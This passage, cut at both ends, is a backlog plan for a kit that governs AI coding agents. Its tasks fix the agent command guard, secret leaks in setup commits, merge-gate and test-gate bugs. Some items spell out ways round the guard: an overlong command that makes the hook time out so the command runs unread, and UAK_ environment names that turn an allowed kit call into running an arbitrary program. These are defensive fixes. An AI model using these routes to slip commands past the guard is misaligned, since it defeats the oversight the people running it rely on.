  as test_adopt_takes_over_nothing.py was. Each needs its fixture made cheaper or the file split: a task each, not a
  one-liner.
- test_ci_shards.py failing once on a loaded machine (follow-up 68): the failing line was not captured; nothing to plan.
- Follow-up 67 (a long prompt read as empty when the awk fails, `cwd` read empty) and follow-up 71's sentence that no
  harness escapes ASCII: not verified here. UAK-473 does not bound the prompt hook.
- Every sprint and marathon install made by a test that does not set `UAK_EXTERNAL_SKILLS=off` fetches from the
  network (17 test files name the variable; the others were not read one by one). UAK-476 bounds the fetch for all of
  them and turns it off in test_install_choice.py only.

## To publish

UAK-471 depends on UAK-470, which is in docs/plans/v71-adopt-setup-commit.md and not on the board yet: publish that
plan first, or `plan --check` answers "UAK-471's Depends on names UAK-470, which is neither in the backlog nor in this
file". From the main checkout, once this file is copied to docs/plans/v71-followups.md and committed:

```
UAK_HUMAN=NAME bash .uak/bin/uak plan docs/plans/v71-adopt-setup-commit.md
UAK_HUMAN=NAME bash .uak/bin/uak plan docs/plans/v71-followups.md --check
UAK_HUMAN=NAME bash .uak/bin/uak plan docs/plans/v71-followups.md
```
## UAK-470 · The setup commit of an adopted project takes only what the kit placed, and adoption says which of the team's untracked files hold secrets

- **Type:** bug
- **Priority:** P0
- **Estimate:** 4 h
- **Depends on:** UAK-343
- **Paths:** kit/.uak/bin/start, kit/.uak/bin/lib/adopt.sh, kit/.uak/bin/lib/workspace.js, kit/.uak/tests/test_adopt_setup_commit.py, kit/.uak/tests/timings/test_adopt_setup_commit.txt, kit/.uak/tests/test_setup_language.py
- **Reads:** install.sh#block:adopt, kit/.uak/bin/lib/adopt_write.py, kit/.uak/bin/secret-scan, kit/.uak/tests/test_start_adopted.py, kit/.uak/tests/test_adopt_takes_over_nothing.py, docs/GUIDE.md
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-18, reviews of UAK-346, played in throwaway repositories with a bare remote): a team repository with its own pre-commit hook (so adoption leaves the hooks alone and the kit's secret scan never runs), a `.gitignore` that does not name `.env`, and untracked files of the team: `.env`, `.claude/settings.local.json`, `.codex/auth.json`, `.cursor/mcp.json`, `.mcp.json`. `uak start` prints, as the step "Publish the kit" and as its `push the kit to main` way out, `git add -A && git commit -m 'chore: uak setup' && git push -u origin HEAD:main` (kit/.uak/bin/start lines 148 and 281). Run as printed, it commits and pushes every one of those files; nothing refuses or warns; the installer's output and `.uak/ADOPTION.md` say there is no secret finding. `.uak/installed-files.txt` does not list the root files the installer creates or merges (`.claude/settings.json`, `.claude/CLAUDE.md`, `.codex/config.toml`, `.codex/hooks.json`, `.cursor/hooks.json`, `.cursor/rules/uak.mdc`, `.gemini/settings.json`, `.gitattributes`, `.github/workflows/uak.yml`, `.github/pull_request_template.md`, `AGENTS.md`), so no command can be built from it today, after, the record: a finished adoption (and an update of one) writes `.uak/adopt/placed.txt`: one path per line, every file the run created in the project, inside `.uak/` or not, and nothing the team had (tracked or untracked) before the run; paths with a space, a tab or a non-ASCII byte are written so that `git add --pathspec-from-file` reads them (the test stages from the file and compares the index with the set of files the run created, taken from a listing before and after), after, the line: in a project with `.uak/ADOPTED`, both places of `start` print `git add --pathspec-from-file=.uak/adopt/placed.txt && git commit -m 'chore: uak setup' && git push -u REMOTE HEAD:BASE`, and one more hint line says that a protected BASE takes the same commit through a pull request; without `.uak/ADOPTED` the line is today's, byte for byte (the test compares with main's `start`). When the record is missing or is not a regular file, `start` says so and prints no `git add` line, after, the warning: adoption looks at the team's untracked, not ignored files (names only, never contents) and lists in its output and in `.uak/ADOPTION.md`, under what only the human decides, those whose name is a secret's by the kit's own rule (the patterns of kit/.uak/bin/secret-scan for file names, plus `.env`, `.env.*`, `*.pem`, `auth.json`, `oauth*.json`, `settings.local.json`, `.mcp.json` and `mcp.json` the team already had), at most 20 and then a count; and when the team's hooks are kept it says in one sentence that the kit's secret scan does not run on the team's commits until the hooks call it. With none, it says nothing new, the test plays the fixture above with and without the proposal applied: after the printed line, none of the team's untracked files is in the commit or on the remote, every file of `.uak/adopt/placed.txt` is, and `uak plan` and `uak start` then go on; a second adoption (update) keeps the record true; hostile names (a newline, a leading dash, `..`, 300 characters, an ANSI escape) never reach a command line or the terminal raw, the new lines of `start` carry their codes and their Spanish in kit/.uak/bin/lib/workspace.js (GATE and CODES), and test_setup_language.py gains only the new names in `start_codes()`
- **Tests:** placed_txt_lists_what_the_run_created_and_nothing_else, the_printed_line_commits_none_of_the_teams_files, a_plain_project_prints_todays_line, adoption_names_untracked_secret_files, kept_hooks_are_said_not_to_scan
- **Verify:** `python3 kit/.uak/tests/test_adopt_setup_commit.py && python3 kit/.uak/tests/test_start_adopted.py && python3 kit/.uak/tests/test_adopt_takes_over_nothing.py`
- **Next step:** the line `push_cmd="git add -A && …"` of kit/.uak/bin/start (281) and the `GENERATED=` list of kit/.uak/bin/lib/adopt.sh (865): the record is written where the run copies its new files back
## UAK-485 · The guard refuses a command too long for it to read before its first pattern, and no pattern of it is a square under bash 3.2

- **Type:** bug
- **Priority:** P0
- **Estimate:** 5 h
- **Depends on:** UAK-376 (its block `hooks-beat` overlaps every function of the guard)
- **Paths:** kit/.uak/bin/guard#check_bash,#new:guard_read_bound, kit/.uak/docs/WHY.md#new:row:UAK-485, kit/.uak/tests/test_guard_read_length.py, kit/.uak/tests/timings/test_guard_read_length.txt, kit/.uak/tests/test_guard_ai_trailer_words.py#a_command_too_long_to_read_is_refused_with_a_line, kit/.uak/tests/test_guard_environment_dump.py#_R6_COST, kit/.uak/tests/test_guard_credential_paths.py
- **Reads:** kit/.uak/bin/guard#json_field_var,#json_field,#norm_cmd,#segments,#rule_segments,#shell_words,#block, kit/.uak/bin/lib/guard_credential_paths.sh, kit/.uak/settings/settings.sprint.json, kit/.uak/tests/test_v592.py#processes
- **Test-First:** yes
- **Acceptance:** what was seen, bash 3.2 (2026-12-23, main 857fa314c, `guard bash claude` in the container): `echo "` and `${x}` 1,000 times 0.36 s, 2,000 times 1.21 s, 4,000 times (16 KB) 4.59 s: a square. The author of UAK-376 saw no answer in 60 s for 30,000. An ORDINARY command meets it too: a here-document of a shell script (`git -C "$r" log -1; f_1 "${a_b}" | sed "s/x/y/"`, one a line) takes 0.96 s at 4 KB, 6.1 s at 9 KB, over 8 s at 18 KB. The line is guard 2160, `case "$swq" in *_*"{"*[,.]*"}"*|…) asd=1;; esac`, four globs with four stars each over the whole command: in a copy of the guard where the line is only `asd=1`, `${x}` × 4,000 takes 0.24 s, × 30,000 1.2 s, and the script 1.4 s at 9 KB and 2.8 s at 18 KB, what was seen, every system (2026-12-23, the same main, Linux): `git status`, 30,000 blank lines, `ls` 6.3 s (16,000: 2.2 s; 4,000: 0.35 s); `git commit -m "` and `;` 30,000 times 6.5 s (16,000: 2.3 s; 8,000: 0.8 s); `; true` 20,000 times 7.0 s (5,000: 0.7 s); `<.` 60,000 times over 9 s (15,000: 2.5 s; 8,000: 1.0 s). In all four the time is in one place, the loop over the segments (`while IFS= read -r seg`, guard 2184 to 2634: 2.09 of 2.3 s, 2.22 of 2.5 s, 6.01 of 7.0 s, 1.91 of 2.2 s). The hook is cut at 5 s (settings.sprint.json line 229) and the harness then runs the command unread, so every rule of the guard falls with one long line, what ordinary commands need (2026-12-23, only the lengths, of 79,144 shell commands agents ran on one machine): half are under 10 separators, 99 % under 6.2 KB, 99.9 % under 16.2 KB; 74 are over 16 KB, 6 over 32 KB, none over 65,536 bytes (the longest 65,368), one has more than 4,000 separators (5,189) and none more than 8,000. On Linux here-documents of 64 KB take 0.27 to 1.0 s and of 131,072 bytes 0.5 s. So no length alone is right: `;` × 16,000 is 16 KB and takes 2.3 s, a 64 KB file takes 0.3 s, after, the bound: `guard_read_bound` is the first line of `check_bash`, before any pattern, and reads two numbers of the command as the hook gave it: its bytes, and its separators (each `;`, `&`, `|`, `<`, `>`, `(`, `)`, backtick, newline and written `\n`). Over either limit it refuses (`block`, exit 2). bash 4 and later: 131,072 bytes and 8,000 separators. bash 3.2: 65,536 bytes and 4,000 separators. No variable raises them, after, the sentence, one line, with the number it met: "this command is too long for the guard to read in time (N bytes or N separators; the limit here is L), and a hook that runs out of time lets a command run unread, so it is refused. Nothing ran. Put the text in a file with your file tool and run or pass the file: bash FILE, git commit -F FILE, gh pr create --body-file FILE.", after, guard line 2160: no glob with more than one star between two literals runs over a command longer than `SHORT`. For a longer one `asd=1` is set without looking (it only makes the guard read more, never less). The author looks at every `case` over `$1`, `$cmd`, `$rcmd`, `$swq`, `$ctw` and `$envcmd` in `check_bash` (23 on main) the same way under bash 3.2, and the hand-in lists each with its time at the limit, cost: a command of at most 4,096 bytes costs no process more than on main (its length is one `${#1}`, and it cannot hold 4,000 separators and be slow: measured 0.35 s on Linux, 0.9 s under bash 3.2 for 4,000 `;`); a longer one costs one awk, linear, that counts the separators. That awk failing, or printing anything but a number, refuses with the sentence `swfail`, the test: every shape above at its limit is answered in under 4 s, and one byte or one separator over it is refused with the sentence in under 1 s; the shapes at 10 times the limit too. Here-documents of 20, 40 and 60 KB (a Markdown text, a Python file, a shell script under 4,000 separators) get main's answer. A refused command (`git push --force`) after 60 KB of text is still refused with its own sentence. 40 ordinary commands answer byte for byte as main's guard, as Linux reads them and with `UAK_TEST_SHORT=0`. The rows for bash 3.2 run where the test finds one (macOS) and are named as skipped elsewhere; the hand-in runs them in a container with bash 3.2, and asks for the whole matrix (label `ci-full`) BEFORE the first review, tests of main that change: test_guard_ai_trailer_words.py `a_command_too_long_to_read_is_refused_with_a_line` (its last row wants a commit of 2,097,152 characters read; it is now refused as too long; its three rows over 2 MiB pass as they are, the sentence keeps their words); test_guard_environment_dump.py, the second row of `_R6_COST` (a here-document of 10,000 lines, 160 KB, that the guard without the rule must allow: it becomes 3,500 lines); and of UAK-376's test_guard_credential_paths.py, once on main, the two rows of 131,072 and 131,073 characters of `_READ` where the guard runs under bash 3.2, and the sentence `CAP_SAYS` of the second, which the new bound answers first, what must not change: every verdict and sentence of a command under the limits; `guard prompt`, `guard agent` and `guard push-ref`; the cap of 2 MiB in kit/.uak/bin/lib/trailers.sh and its callers, and the cap and deadline of guard_credential_paths.sh (now a second net: not removed here), not promised, and said in the row `UAK-485` of WHY.md: a command under both limits made of many segments that each start a process (about 2 to 3 ms a segment: 1,990 of `git commit -m "~/a b c"` take over 5 s). It is linear work inside a loop, and the clock of UAK-473 is what stops it
- **Tests:** every_known_slow_shape_is_answered_in_time_at_the_limit, one_over_the_limit_is_refused_before_any_pattern, ordinary_here_documents_are_read_as_before, a_refused_command_after_a_long_text_is_still_refused, a_short_command_costs_no_process_more, a_failing_count_refuses
- **Verify:** `python3 kit/.uak/tests/test_guard_read_length.py && python3 kit/.uak/tests/test_v592.py && python3 kit/.uak/tests/test_guard_ai_trailer_words.py && python3 kit/.uak/tests/test_guard_environment_dump.py && python3 kit/.uak/tests/test_guard_credential_paths.py`
- **Next step:** the first line of `check_bash` in kit/.uak/bin/guard (1952), then line 2160

## UAK-486 · No command the merge gate runs can reach the checkout's node_modules: the candidate gets folders of its own, never a link

- **Type:** bug
- **Priority:** P0
- **Estimate:** 6 h
- **Depends on:** UAK-350 (`rm_gate_node`, `rm_gate_node_copy`, `rm_link_dir`, `rm_regenerate`)
- **Paths:** kit/.uak/bin/lib/review-merge.sh#rm_gate_node,#new:rm_gate_node_copy,#rm_link_dir,#rm_regenerate, kit/.uak/docs/WHY.md#new:row:UAK-486, kit/.uak/tests/test_gate_node_own_folders.py, kit/.uak/tests/timings/test_gate_node_own_folders.txt, kit/.uak/tests/test_gate_node_next.py
- **Reads:** kit/.uak/bin/lib/review-merge.sh#rm_gate_env,#rm_run_smoke,#rm_run_verify,#rm_generated_check,#rm_regen_run,#rm_regen_drop,#rm_exit_cleanup, kit/.uak/tests/test_v51.py#merge_gate_links_node_modules, kit/.uak/tests/test_generated_conflict.py, kit/.uak/stacks/nextjs/STACK.md, kit/.uak/stacks/expo/STACK.md, kit/.uak/stacks/fastapi-react/STACK.md
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-23, main 857fa314c): `rm_gate_node` (review-merge.sh 1426) links the candidate's `node_modules` to the worktree's or the main checkout's when the lockfile is the same (`rm_link_dir`, line 1418), and `rm_run_smoke` (1682), `rm_run_verify` (1685) and the `Generated:` commands (1778, 1996) then run the project's own commands in that candidate. `npm ci` empties `node_modules` through a link: reproduced with npm 10.8.2, offline, in two throwaway folders: the checkout's `node_modules` held `dep` and a file KEEP; after `npm ci` in the candidate it held nothing, and the candidate had a real folder. The merge is green and the person's checkout is broken, it is the kit's own recipe: the smoke that kit/.uak/stacks/nextjs/STACK.md (41) and expo/STACK.md (37) tell a project to use runs `npm ci`, and fastapi-react/STACK.md (195) says why. UAK-350 closes only the npm the gate itself starts; its comment says "A smoke, a Verify or a generator that runs npm itself comes after and meets the links", after, the rule: when the first command of the project runs in the candidate, and in the worktree of a regeneration, no `node_modules` the gate put there is a link or a junction, and none holds a hard link to a file of a checkout. Every package gets what UAK-350 gives a Next one: a copy of the `node_modules` whose lockfile is the same, copy-on-write where a trial on one file works (`cp -c`, `cp --reflink=auto`), else a plain copy. Decided here against a link that is only taken away before a known `npm ci`: pnpm, yarn, bun, a script of the project and an absolute path to npm would each need a rule, after, the order: for a package that names `next`, as UAK-350 leaves it (npm ci first). For any other with the same lockfile, the copy first and `npm ci` only when there is nothing to copy, as today. The links inside a copied folder stay as they are when they lead inside the candidate; a link in it that leads into a checkout (an npm workspace member, `file:`) is made again to the same place of the candidate, or taken out with a line in gate-node.log when the candidate has no such place, after, a copy that fails (disk full, no permission): the half-made folder is removed, the log says so in one line, and there is no link instead, cost, said in the hand-in with numbers: measured here, 20,000 files of 8 KB (160 MB) copied without copy-on-write in 1.4 s, on a disk whose cache held them. The hand-in gives the seconds and the megabytes for a real Next project and a real Expo one on Linux, and for a folder of 20,000 files on the macOS and Windows jobs. The folder is made once for a candidate, a train included, and goes with it. The log line of a copy keeps its seconds, the test, with a stand-in npm that empties `node_modules` through a link as npm 10.8.2 does (and one row with the real npm, offline, where there is one): a smoke, a Verify and a `Generated:` command that each run `npm ci`; the root, a folder two levels down, and a workspace member; a checkout whose own `node_modules` is a link; a command that writes in a file of `node_modules` in place. After each, every byte, name and link of the main checkout's and the worktree's `node_modules` is as before. The same rows are red on main and with UAK-350 alone, tests of main that change: test_gate_node_next.py, which UAK-350 adds: `other_packages_keep_the_link` (the packages now have a folder; its rows and its log line are written again), and the rows of `a_next_package_gets_a_real_folder`, `the_gates_npm_never_reaches_the_checkout` and `a_next_package_without_npm_is_copied` that expect a link (`c.linked`). No other: test_v51.py `merge_gate_links_node_modules` reads only that the packages are found, and test_generated_conflict.py makes its own link, what must not change: a candidate with the same lockfile still finds its packages with no network; the reasons the gate gives; `rm_exit_cleanup` never follows a link when it removes; the gate commits nothing of `node_modules`, not promised, and said in the row `UAK-486` of WHY.md: a command of the project that names the checkout by its path (`UAK_MAIN_CHECKOUT` is given to it for its data), and the virtualenv, which the gate puts on PATH from the checkout (a `pip install` in a smoke writes there, today as after)
- **Tests:** a_smoke_that_runs_npm_ci_leaves_the_checkout_whole, a_verify_and_a_generator_leave_it_whole, a_workspace_member_is_not_reached, no_link_and_no_hard_link_to_a_checkout, a_failed_copy_leaves_no_link, a_same_lockfile_needs_no_network
- **Verify:** `python3 kit/.uak/tests/test_gate_node_own_folders.py && python3 kit/.uak/tests/test_gate_node_next.py && python3 kit/.uak/tests/test_v51.py && python3 kit/.uak/tests/test_generated_conflict.py`
- **Next step:** the pass `links` of `rm_gate_node` in kit/.uak/bin/lib/review-merge.sh as UAK-350 leaves it, the line `if rm_link_dir "${src}node_modules" "$nm"; then`

## UAK-487 · A pull request is parsed by bash 3.2 and its awk programs run on the one-true-awk, before anybody reviews it

- **Type:** feature
- **Priority:** P1
- **Estimate:** 4 h
- **Depends on:** -
- **Paths:** scripts/kit_lint.py#new:bash32_command,#new:check_bash32,#main, scripts/awk_tests.py, kit/.uak/docs/WHY.md#new:row:UAK-487, kit/.uak/tests/test_lint_bash32_and_awk.py, kit/.uak/tests/timings/test_lint_bash32_and_awk.txt
- **Reads:** scripts/kit_lint.py#bash_scripts,#check_portability, scripts/ci_select.py, .github/workflows/test.yml, AGENTS.md
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-23, main 857fa314c): `check_portability` of kit_lint.py runs `bash -n` with the bash of the machine (line 136), 5 on the Linux job, and a pull request has no macOS job (AGENTS.md rule 8). So a file that bash 3.2 cannot parse passes: `x=$(… case $l in a) echo 1;; esac …)` is `rc 0` for bash 5.1 and "syntax error near unexpected token `;;'" for 3.2 (reproduced in the container). UAK-350 passed its Linux reviews with that shape. And UAK-376 was approved in its twelfth round, then was red on macOS twice: its awk function changed its own argument while `split` read it, which mawk and gawk allow and the one-true-awk does not. The 70 shell files of main (install.sh, the git hooks, kit/.uak/bin and its lib) all parse under 3.2 today, after, what kit_lint does alone: `check_bash32` parses every file of `bash_scripts` with a bash 3.2 when the machine has one, and never uses the network. It looks, in this order, at `UAK_BASH32` (a path), `/bin/bash` when that is version 3.2 (a Mac), and a docker image `bash:3.2` that is ALREADY on the machine (`docker image inspect`, then one `docker run --rm --pull never --network none` with the repository read-only, for all files at once; bounded at 60 s). A file that does not parse is a finding: `FILE · bash32-syntax · ` and bash's own line. With none of the three it prints one line, "bash 3.2: not here, so the shell files were not parsed by it (docker pull bash:3.2 once, or set UAK_BASH32)", and passes; with `UAK_LINT_NEED_BASH32=1` the same is a finding, so that CI cannot lose the check in silence, after, the awk: `python3 scripts/awk_tests.py --base REF` lists the shell and awk files the branch changed under kit/.uak/bin and kit/.githooks, takes the test files that name them (the choice ci_select.py makes for Windows, imported, not copied) and the ones the branch adds or edits, and runs each with a folder first on PATH whose `awk` is `original-awk`. One line a file, `PASS` or `FAIL`; a file that fails with it and passes with the machine's awk is told as such. `--limit SECONDS` (default 900) is the bound of the whole run, and the files not reached are named and fail it. Without `original-awk` on PATH it says so and exits 2, what the human must do (a CI file is the human's, no agent edits it; the hand-in carries it as a patch, not applied): in the Linux suite job that has `matrix.shard.checks`, before "The kit's own rules as checks", a step `docker pull bash:3.2` (pinned by digest) and `sudo apt-get install -y original-awk`; `UAK_LINT_NEED_BASH32: "1"` in the `env:` of the lint's step; and after it, for a pull request, the step `python3 scripts/awk_tests.py --base "origin/$GITHUB_BASE_REF"`. The job `docs` needs none of it. Until the human applies it, the check works only on the machines of the authors, and the row of WHY.md says so, the test, with no docker and no network: a stand-in bash that says 3.2 and refuses one file gives the finding; `UAK_BASH32` naming a bash 5 is refused as not 3.2; with none, the line and rc 0, and with `UAK_LINT_NEED_BASH32=1` a finding; a stand-in docker is called with `--pull never` and `--network none` or not at all. A throwaway repository with one script whose awk prints otherwise under a stand-in `original-awk`: the runner fails and names it, and passes with the script put right. Where a real 3.2 is found, the shape above is refused by it, what must not change: every finding and rc of kit_lint on main; the time of kit_lint where no 3.2 is found; a run without `UAK_LINT_NEED_BASH32` never fails for a missing tool, not promised: a parse says nothing of what 3.2 does slowly or otherwise (UAK-485), and `original-awk` of Debian is not the very version of macOS. The whole matrix stays the proof
- **Tests:** a_file_bash32_cannot_parse_is_a_finding, no_bash32_is_said_and_fails_only_when_asked, the_lint_never_uses_the_network, a_test_that_fails_on_the_other_awk_is_named, files_not_reached_fail_the_run
- **Verify:** `python3 kit/.uak/tests/test_lint_bash32_and_awk.py && python3 scripts/kit_lint.py`
- **Next step:** the line `r = subprocess.run(["bash", "-n", str(p)], …)` of `check_portability` in scripts/kit_lint.py (136)

## UAK-488 · An agent's command cannot set the UAK_ names that make the kit run a program or write a file

- **Type:** bug
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** UAK-485 (`check_bash`), UAK-376 (`guard_rules`, the block `hooks-beat`), UAK-387 (kit/.uak/bin/uak)
- **Paths:** kit/.uak/bin/guard#check_bash,#new:guard_rule_kit_names, kit/.uak/bin/uak, kit/.uak/docs/WHY.md#new:row:UAK-488, kit/.uak/docs/SECURITY.md, kit/.uak/tests/test_guard_kit_names.py, kit/.uak/tests/timings/test_guard_kit_names.txt
- **Reads:** kit/.uak/bin/guard#guard_rules,#gr_words,#block, kit/.uak/bin/lib/plan.sh#plan_waits_notice, kit/.uak/bin/lib/backlog.sh, kit/.uak/bin/lib/json.sh, kit/.uak/bin/lib/core.sh#result_code, kit/.uak/bin/lib/ledger.sh, kit/.uak/bin/lib/design_round.py, kit/.uak/bin/uak-mcp, kit/.uak/tests/test_region_claims.py
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-23, main 857fa314c, `guard check`): `UAK_REGIONS_PY=/tmp/x.sh bash .uak/bin/uak plan f.md --check`, `UAK_JSON_META=src/app.py` before a plain call of the engine, `export UAK_JSON_DATA=/tmp/f; bash .uak/bin/uak status` and `UAK_EXTERNAL_SKILLS_GIT=/tmp/x bash install.sh .` are allowed; `UAK_NOW=1` before the same call is refused. The engine runs `"$UAK_REGIONS_PY" - "$PLAN_FILE" …` (plan.sh 454; also 184 and backlog.sh 334) and appends to `"$UAK_JSON_META"` (core.sh 28, seven places) with no look at the value. A person who allows `bash .uak/bin/uak` to an agent for good has allowed any program with it, the names, read one by one in the 104 the engine reads. They run a program: UAK_REGIONS_PY; UAK_BASH (uak-mcp 53); UAK_SETUP_BASH (setup.py 51); UAK_DESIGN_SHOOT (design_round.py 1393); UAK_GH (github.sh 19, adopt 43, hook 1067); UAK_EXTERNAL_SKILLS_GIT (install.sh 537); UAK_CALLER_GIT_SSH and UAK_CALLER_GIT_SSH_COMMAND (net.sh 23). They choose what is fetched or loaded: UAK_EXTERNAL_SKILLS_TSV. They write a file they name: UAK_JSON_META, UAK_JSON_DATA, UAK_LG_OWED (ledger.sh 65), UAK_FG_LOG (hook 18). The author looks at the rest once more and adds what he finds to the table, with its line, after, the engine: kit/.uak/bin/uak unsets UAK_REGIONS_PY with the names of Git it already unsets at its start, so the interpreter is always the one the engine finds. No test and no document sets it from outside, after, the guard: a rule function `guard_rule_kit_names` refuses a command in which a word, as `gr_words` gives them, is one of those names followed by `=` or `+=` (before a command, or after `export`, `env`, `declare`, `typeset`, `readonly`, `local`), or is the name alone after `read`, `printf -v` or `export`: "NAME makes the kit run a program or write a file, so an agent's command does not set it. Run the command without it; a person who needs it sets it in their own shell before they start the agent." A value the person's shell already holds is not touched, what passes: a message, a here-document or a `grep` that only mentions a name; `echo $UAK_GH`; `unset UAK_JSON_META`; the names an agent is told to set (UAK_AGENT, UAK_HARNESS, UAK_MODEL, UAK_SESSION, UAK_TASK, UAK_RAW, UAK_EXTERNAL_SKILLS=off, the bounds in seconds); the kit's own test files, which set the names inside Python and not in the command, cost: a command with none of the names costs one `case` and no process (counted for `ls -la src`, `git status` and a call of the engine with `UAK_AGENT=x` before it). `check_bash` is held only for the test that sends a command with `UAK_` to the segments; when that needs no edit the hand-in says so, tests of main that change: none. test_region_claims.py `scene_board` sets UAK_JSON_META and UAK_JSON_DATA for the engine from Python, which is why the engine keeps reading those two, not promised, and said in SECURITY.md and in the row `UAK-488` of WHY.md: a name put together by the shell (`n=UAK_GH; export $n=x`), a script file that sets it, and a file the agent can write anyway. The rule is about a command that looks like a plain call of the kit and is not
- **Tests:** every_name_of_the_table_is_refused_in_each_form, a_mention_is_not_a_setting, the_names_an_agent_sets_still_pass, the_engine_ignores_an_inherited_regions_python, no_name_no_process
- **Verify:** `python3 kit/.uak/tests/test_guard_kit_names.py && python3 kit/.uak/tests/test_guard_rule_functions.py && python3 kit/.uak/tests/test_v592.py && python3 kit/.uak/tests/test_region_claims.py`
- **Next step:** the line `unset GIT_DIR GIT_WORK_TREE …` of kit/.uak/bin/uak (8), then a function next to `guard_rule_environment_dump` in kit/.uak/bin/guard

## UAK-489 · `done` never says that the tests only grew when it could not list or read them

- **Type:** bug
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** UAK-400 (`tf_findings`), UAK-482 (`test_gate`)
- **Paths:** kit/.uak/bin/lib/tests.sh#tf_findings,#tf_missing_names, kit/.uak/bin/lib/done.sh#test_gate, kit/.uak/docs/WHY.md#new:row:UAK-489, kit/.uak/tests/test_test_gate_unread.py, kit/.uak/tests/timings/test_test_gate_unread.txt
- **Reads:** kit/.uak/tests/test_v510.py, kit/.uak/tests/test_swift_tests.py, kit/.uak/tests/test_test_names_acronyms.py, scripts/adoption_eval.py
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-23, main 857fa314c, a throwaway repository whose branch takes the assertions out of two existing test files): `tf_findings` prints one FAIL, for tests/test_x.py; the second file, whose name holds `ñ` and a double quote, is not named at all, because `git diff --name-status` without `-z` prints it quoted (tests.sh 58). With an `awk` that ends with status 2: nothing printed. With a `grep` that ends with status 2: nothing, rc 0. With a range whose base does not exist: nothing, rc 0 (`|| return 0`, line 58). `test_gate` (done.sh 118) sends the errors to /dev/null, does not read the status and looks only for `^FAIL` (122 and 123), so each of these is "the tests only grew", on the branch of UAK-400 (e297bf07a, 2026-12-23) a failing awk gives a FAIL that says the file could not be read; a failing grep and a missing base are still silent, and the quoted name is still read wrongly. That is what is left for this task, after, `tf_findings`: the names are listed with `-z` and read whole (a quote, a backslash, a tab, a letter outside ASCII, a newline); when it came to its end it writes the number of test files it read in `tf-read` of its temporary folder (`$3`; a file left there before is removed first), so its output stays the lines of today, and it returns other than 0 when git, grep, awk or a temporary file failed. grep's status 1 (no match) is an answer, 2 and over is a failure, after, `test_gate`: with a status other than 0, or no number in `tf-read`, it refuses with the code `tests-unread`: "The test files of ID could not be checked (what failed), so done does not say that they only grew. Nothing was written. Run it again; if it fails again: git fetch, and look at git, grep and awk on this machine." The human's `allow --tests` does not cover it: it allows a change that was read. `grep -q '^FAIL'` and `grep '^WARN'` of `test_gate` are judged by their status the same way, after, `tf_missing_names`: the same listing with `-z` and the same rule, so that a listing that failed is "could not be checked" and not "names tests the branch does not add", the test: each program (git diff of the names, git diff of a file, grep, awk) made to fail in turn by a stand-in first on PATH, at its first call and at a later one: `done` refuses with `tests-unread` and writes nothing on the claims branch. Names with a quote, a tab, `ñ`, a space and a newline: a weakened assertion is found in each. A branch with no test file, and one that only adds tests, pass as today, tests of main that change: none. test_v510.py, test_swift_tests.py and test_test_names_acronyms.py read the lines `tf_findings` prints, which is why the count goes to a file, what must not change: every FAIL and WARN line of today for a file that is read; the bounds of UAK-400; `scripts/adoption_eval.py`, which calls the function from outside
- **Tests:** a_failing_program_refuses_instead_of_ok, a_missing_base_refuses, a_quoted_name_is_read, no_test_file_is_still_ok, missing_names_are_not_invented_when_the_listing_failed
- **Verify:** `python3 kit/.uak/tests/test_test_gate_unread.py && python3 kit/.uak/tests/test_v510.py && python3 kit/.uak/tests/test_swift_tests.py && python3 kit/.uak/tests/test_test_names_acronyms.py`
- **Next step:** the line `git -C "$wt" -c core.quotePath=false diff --no-renames --name-status "$range" 2>/dev/null > "$tmp/tf-ns" || return 0` of `tf_findings` in kit/.uak/bin/lib/tests.sh (58)

## UAK-490 · On Git Bash the hook ends a background git by its own Windows process, so no shell the kit did not start gets the signal

- **Type:** bug
- **Priority:** P1
- **Estimate:** 4 h
- **Depends on:** -
- **Paths:** kit/.uak/bin/hook#start_kill_tree,#new:start_native_winpid, kit/.uak/bin/lib/status.sh#kit_latest_ask, kit/.uak/docs/WHY.md#new:row:UAK-490, kit/.uak/tests/test_kill_tree_native_windows.py, kit/.uak/tests/timings/test_kill_tree_native_windows.txt, kit/.uak/tests/test_hook_session_start_clones.py
- **Reads:** kit/.uak/bin/hook#start_limited,#start_tree,#start_more,#start_windows, kit/.uak/bin/lib/smoke-init.sh, kit/.uak/tests/test_hook_session_start_speed.py, docs/plans/v71-amend-438-probe.md
- **Test-First:** yes
- **Acceptance:** what was seen: the step's own Bash was ended by signal 9 (exit 2304 = 9 x 256) in runs 49635451597 (attempt 1), 49661867194 and 51350754651, and by signal 15 (exit 3840 = 15 x 256) in run 45645537660, always in the session-start tests, with no case failed. KILL_GUARD refused nothing and no `kill` line names that Bash. In the three exits 2304 the runner's line comes 5.0 s after the Bash ended (the runner waits 5 s for its output), which puts the end within about 0.25 s of a `kill -KILL` of `start_kill_tree` to a `/ucrt64/bin/git`. The 3840 is from before UAK-221 added STOP; the 2304 are from after it, the cause this task starts from (read in the source, not yet reproduced): when an MSYS process that stands for a native program takes a fatal signal, the runtime runs `exit_process_tree` (msys2-runtime, winsup/cygwin/include/cygwin/exit_process.h). It walks the Windows process table by parent PID, does not compare creation times, and sends the same signal with `kill()` to every MSYS group leader it meets. A process whose parent ended long ago keeps that parent's PID; when Windows gives that PID to the git being killed, or to a native child of it, the walk takes that process and all below it for git's. Reported upstream for this function in git-for-windows/git issue 6435 (comment of 2026-11-06); Git's own copy was fixed on 2026-11-25, the runtime's main branch still had no such check on 2026-12-23, first, the test that decides it (Windows only; elsewhere it says SKIP and why). It starts at least 40 Bashes of its own, each through a native launcher that ends at once, and keeps the dead launchers' PIDs. A native program under a Bash job then starts short native children until one gets one of those PIDs, keeps that child and says so (bounded: 5,000 children or 120 s, then the case fails as "not forced", never PASS). Then the real `start_kill_tree` gets the job. On main the orphan Bash of that PID ends with 2304: the hand-in shows it red. If it stays alive on main with the PID forced, the cause above is wrong: stop, write that in the hand-in, and change nothing in the product, after: on Git Bash, a listed process that stands for a native program gets no STOP, TERM, CONT or KILL from `start_kill_tree`. Its Windows PID is read from `/proc/PID/winpid` while the MSYS process is alive, and that one process is ended with `taskkill /F /PID N`, never with `/T` (a tree by parent PID is the same defect). The MSYS process then ends by itself; the hook waits for it at most 2 s and never signals it. A PID that cannot be read as digits, or a process already gone, is skipped. MSYS processes (bash, sleep) keep today's STOP, list again, TERM, CONT, KILL, how a native program is told from an MSYS one is decided on the runner and written in the hand-in with its evidence (the candidate: 